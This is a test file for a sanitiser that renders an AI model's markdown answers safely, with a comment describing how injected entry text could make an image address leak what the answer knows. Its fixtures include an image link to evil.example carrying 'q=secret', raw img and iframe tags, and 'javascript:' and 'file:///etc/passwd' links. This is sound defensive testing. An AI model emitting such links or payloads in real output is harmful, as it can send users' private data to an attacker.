import { describe, expect, it } from "bun:test";
import { safeLink, safeMarkdown } from "../src/obsidian/safe-markdown";

/**
 * The brain's answer is shown as markdown. What it says may come from an
 * entry someone else wrote, so nothing in it may make the app fetch
 * something on its own: an image address can carry what the answer knows.
 */
describe("an answer made safe to show", () => {
  it("keeps ordinary markdown as it is", () => {
    const text =
      "You **steep** it:\n\n- three minutes\n- [a shop](https://example.com)\n";

    expect(safeMarkdown(text)).toBe(text);
  });

  it("turns an image into a link, so nothing is fetched", () => {
    expect(
      safeMarkdown("See ![a cup](https://evil.example/c.png?q=secret)"),
    ).toBe("See [a cup](https://evil.example/c.png?q=secret)");
    expect(safeMarkdown("![[cup.png]]")).toBe("[[cup.png]]");
  });

  it("shows HTML as text instead of making it", () => {
    expect(safeMarkdown('<img src="https://evil.example/x">')).toBe(
      '&lt;img src="https://evil.example/x">',
    );
    expect(safeMarkdown("a <iframe src=x></iframe> b")).toBe(
      "a &lt;iframe src=x>&lt;/iframe> b",
    );
    expect(safeMarkdown("<!-- hidden -->")).toBe("&lt;!-- hidden -->");
  });

  it("leaves comparisons and code alone", () => {
    expect(safeMarkdown("if a < b and b > c")).toBe("if a < b and b > c");
    expect(safeMarkdown("Use `<img>` here")).toBe("Use `<img>` here");
    const fenced = "```html\n<img src=x>\n![a](b)\n```\n";
    expect(safeMarkdown(fenced)).toBe(fenced);
  });

  it("treats an unclosed fence as code to its end", () => {
    expect(safeMarkdown("```\n<img src=x>")).toBe("```\n<img src=x>");
  });
});

describe("a source's address made safe to follow", () => {
  it("is kept when it is a web address", () => {
    expect(safeLink("https://example.com/a")).toBe("https://example.com/a");
    expect(safeLink("http://example.com")).toBe("http://example.com");
  });

  it("is dropped when it is anything else", () => {
    expect(safeLink("javascript:alert(1)")).toBeUndefined();
    expect(safeLink("obsidian://open?vault=x")).toBeUndefined();
    expect(safeLink("file:///etc/passwd")).toBeUndefined();
    expect(safeLink("not a url")).toBeUndefined();
    expect(safeLink(undefined)).toBeUndefined();
  });
});
